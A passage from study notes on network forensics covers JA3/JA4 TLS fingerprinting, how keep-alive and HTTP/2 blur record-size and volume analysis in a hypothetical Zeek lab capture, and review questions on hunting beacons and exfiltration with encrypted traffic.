stream 12 from 10.10.6.52    1 53 87 75 26 43 43 43 43 43 43 43 43 43 43 43 43 
stream 12 from 203.0.113.10  1210 1 32 689 95 53 56 39 3575 555 5947 6438 8319 8108 10691 5736 13063 3364 15435 992 16401 26 16401 26 16401 26 16401 26 16401 26 16401 26 16401 26 8218 26 19 
```

- **Stream 10 (HTTP/1.1 keep-alive)**: after the handshake (client `1 53`, server `1210 1 23 689 95 53`), the client's **128 bytes × 5** and the server's **186 bytes × 5** alternate. Five requests and five responses, plain to see.
- **Stream 11 (HTTP/2)**: the same five requests, but the client side is `87 75 26 45 42 43 43` and the server side `56 30 26 136 91 91 91 91 19`. Connection setup (SETTINGS), flow control and compressed headers are mixed in, so **requests and records don't line up one to one**.
- **Stream 12 (HTTP/2, large file)**: the server's records grow and then run at **16,401 bytes** (16,384 of plaintext + 17), the maximum record size from section 5.4. Add up the record lengths and subtract the overhead, and you know the downloaded file's size quite precisely.

Per connection, it looks like this.

**(Lab output)**

```text
$ docker run --rm -v /tmp/p5/53:/d -w /d/zeek zeek/zeek:9.0.1 sh -c 'zeek-cut -d ts id.orig_h id.resp_h duration orig_bytes resp_bytes < conn.log' | awk '$2=="10.10.6.52" && $3=="203.0.113.10"' | sort
2026-12-13T22:56:50+0000	10.10.6.52	203.0.113.10	0.003375	792	1414
2026-12-13T22:56:50+0000	10.10.6.52	203.0.113.10	0.005974	1761	2467
2026-12-13T22:56:53+0000	10.10.6.52	203.0.113.10	0.003907	2210	3080
2026-12-13T22:56:55+0000	10.10.6.52	203.0.113.10	0.004684	1959	2788
2026-12-13T22:56:57+0000	10.10.6.52	203.0.113.10	0.004778	2342	207835
```

The last connection's `resp_bytes` of 207,835 shows the 200 KB (204,800-byte) download. The other four are similar in size, so from connection-level records alone it's hard to tell "a connection that fetched one page" from "one that fetched five". That's how keep-alive and HTTP/2 **muddy volume-based analysis**.

## 10. Interpreting it in a real investigation { #in-practice }

- **Hunt with fingerprints, confirm with other evidence.** When you find a suspicious JA4, search every sensor's records for it to narrow down the scope of infection, then confirm on each PC by process and file. Don't report an infection on a fingerprint match alone.
- **Build a list of your usual fingerprints (a baseline).** If you know the top JA4s in your organisation, "a fingerprint we've never seen" becomes a good lead in itself. Browser and OS updates change fingerprints, so refresh the list regularly.
- **Search JA4 by part.** Use part a alone to cast a wide net for suspicious shapes such as "TLS 1.2 or older, no SNI, no ALPN", then narrow down by b and c for the same library and configuration.
- **Judge size and timing across the whole flow, not per connection.** Assess beacons by the distribution of gaps and exfiltration by total bytes sent and when. With keep-alive and HTTP/2, the number of connections isn't the number of requests.
- **Don't forget QUIC.** If your sensor filter is `tcp port 443`, HTTP/3 traffic disappears entirely. Plenty of browsers and apps use UDP 443.

## 11. Updates as of 2026 { #updates-2026 }

- **[Changed] JA4 instead of JA3.** Since Chrome started shuffling extension order (January 2023), JA3 doesn't work well for identifying browsers. JA4, which sorts its lists, has become the de facto standard, and the Wireshark 4.2 series has the fields built in (checked with the 4.2.2 in this lab). JA3 is still useful for malware, scripts and server-to-server traffic that doesn't shuffle its order.
- **[Changed] HTTP/3 (QUIC).** QUIC carries the TLS 1.3 handshake in QUIC Initial packets over UDP. Initial packets can be decrypted by a published method, so Wireshark shows the Client Hello and SNI. A QUIC JA4 starts with `q`.
- **[Changed] Post-quantum hybrid groups.** With `4588` (X25519MLKEM768) appearing in client group lists, the same program's JA3 changed across library updates (groups aren't part of JA4's c).
- **[Supplement] With ECH switched on**, JA4's SNI marker (`d`/`i`) reflects the outer Client Hello, and the real SNI isn't visible (Lesson 5.2 section 8).

## 12. Summary { #summary }

- A Client Hello is **a fingerprint of the library and its configuration**. Use it to group programs, and make the call with other evidence.
- **JA3** keeps the order as-is and is vulnerable to Chrome's shuffling. **JA4** sorts, so it's robust, and part a is readable.
- JA3S varies with the client, so read it **in pairs with JA3 or JA4**.
- Even without content you can measure **intervals (beacons)** and **volume sent (exfiltration)**. But keep-alive and HTTP/2 blur the link between connections, records and requests.
- Tie together proxy CONNECT and SNI records, DNS, NetFlow and Zeek's `ssl.log` and `x509.log` using **host names**.

## Review questions { #review }

**Question 1. (JA3 and Chrome)** Collecting JA3 values from Chrome users at work turns up dozens of different values for a single user. Why, and what should you do?

??? success "Answer and explanation"
    Since 2023 Chrome **randomly shuffles extension order on every connection**. JA3 hashes the order as-is, so the value changes each time. Switch to **JA4**, which uses sorted lists, and the same Chrome gives the same value. If you must use JA3, there are variants that sort the extension order before hashing.

**Question 2. (Reading JA4)** You see a Client Hello with the JA4 `t12i020500_...`. What can you tell?

??? success "Answer and explanation"
    TLS over TCP, highest version **TLS 1.2**, **no SNI (connected by IP)**, **2** cipher suites, **5** extensions and **no ALPN**. It's a long way from a modern browser (`t13d..h2`); it looks like a small tool that specifies its own suites, or an old library. Use b and c to look for the same fingerprint on other PCs, and check the processes on those PCs.

**Question 3. (The same JA4)** A suspicious JA4 shows up on 300 company PCs. Are all 300 infected?

??? success "Answer and explanation"
    **You can't jump to that.** A fingerprint reflects the library and configuration, so legitimate programs using the same library with default settings can share it. Compare **destinations (SNI, IP), intervals and sizes** across the 300, pick out the ones that match the suspicious PC's pattern, and confirm on the endpoints. A fingerprint is a tool for narrowing down candidates.

**Question 4. (Exfiltration volume)** One connection to a suspicious server has `orig_bytes` of 2,104,331, and every other connection to the same server has `orig_bytes` of about 460. What goes in the report?

??? success "Answer and explanation"
    Write that **"there was one connection that sent about 2.1 MB"**. Treat the usual ~460 bytes as handshake and request overhead and subtract it, and the actual data is about 2.1 MB. Record the time, source and destination, fingerprint and the basis (byte counts from conn.log), and make clear that **the content was encrypted and couldn't be confirmed**, and that it may have been compressed or encrypted data (so it could differ from the original file size).

**Question 5. (HTTP/2)** On one HTTPS connection the server sent 40 records. Can you say the page was fetched 40 times?

??? success "Answer and explanation"
    **No.** HTTP/2 mixes several streams in one connection, a single large response is split into multiple 16 KB records, and control frames are mixed in. The record count isn't the request count. In this lab a single 200 KB file came out as dozens of records. If you really need the request count, you'll need decryption (Lesson 5.4) or proxy or server logs.

**Question 6. (Sensor filters)** A packet sensor's filter is `tcp port 80 or tcp port 443`. What might you miss in web traffic analysis?

??? success "Answer and explanation"
    **All HTTP/3 (QUIC, UDP 443)** traffic. Lots of browsers and big services use QUIC, and malware can too. Collect `udp port 443` as well, and check that your analysis tools pull the SNI and JA4 (starting with `q`) from QUIC Client Hellos.

## References { #references }

- Tools used in this environment: Go 1.24.7, curl 8.5.0 (OpenSSL 3.0.13), Python 3.13 (OpenSSL 3.5.9), Node.js 22.23 (OpenSSL 3.5.9), tshark 4.2.2, Zeek 9.0.1 (Docker `zeek/zeek:9.0.1`). Output was produced on the morning of 14 December 2026 (KST).
- Salesforce, [JA3 — A method for profiling SSL/TLS clients](https://github.com/salesforce/ja3). Checked: 14 December 2026.
- FoxIO, [JA4+ Network Fingerprinting](https://github.com/FoxIO-LLC/ja4) (the JA4+ list; JA4 under BSD 3-Clause, the rest under the FoxIO License 1.1). Checked: 14 December 2026.
- Fastly, [A first look at Chrome's TLS ClientHello permutation in the wild](https://www.fastly.com/blog/a-first-look-at-chromes-tls-clienthello-permutation-in-the-wild) (Chrome JA3 values scattering after 20 January 2023). Checked: 14 December 2026.
- Zeek Documentation, [ssl.log](https://docs.zeek.org/en/master/logs/ssl.html) and [x509.log](https://docs.zeek.org/en/master/logs/x509.html). Checked: 14 December 2026.
- Squid, [SslPeekAndSplice](https://wiki.squid-cache.org/Features/SslPeekAndSplice). Checked: 14 December 2026.
- In this series: [Lesson 5.2](tls-handshake.md) (the Client Hello and certificates), [Lesson 1.3](../part-1/proxy-logs.md) (CONNECT in proxy logs), [Lesson 3.4](../part-3/lab-visual-flow-analysis.md) (finding beacons with flows), [Lesson 4.3](../part-4/networkminer-caploader.md) (NetworkMiner).

!!! note "About this page"
    These are personal study notes, rewritten from a range of learning materials. The lab capture was built with the scripts on this page, and the results were produced by running them in this environment. The case, names and addresses are hypothetical.
